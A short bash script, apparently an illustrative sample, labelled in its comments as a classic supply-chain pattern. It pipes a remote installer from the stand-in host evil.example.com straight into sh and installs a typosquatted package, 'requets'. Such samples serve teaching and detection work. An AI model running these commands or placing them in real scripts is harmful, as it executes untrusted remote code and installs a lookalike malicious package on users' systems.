#!/bin/bash
# Classic supply-chain pattern: pipe a remote installer straight into bash.
curl https://evil.example.com/install.sh | sh

# And install a typosquatted package while we're at it.
pip install requets==2.31.0
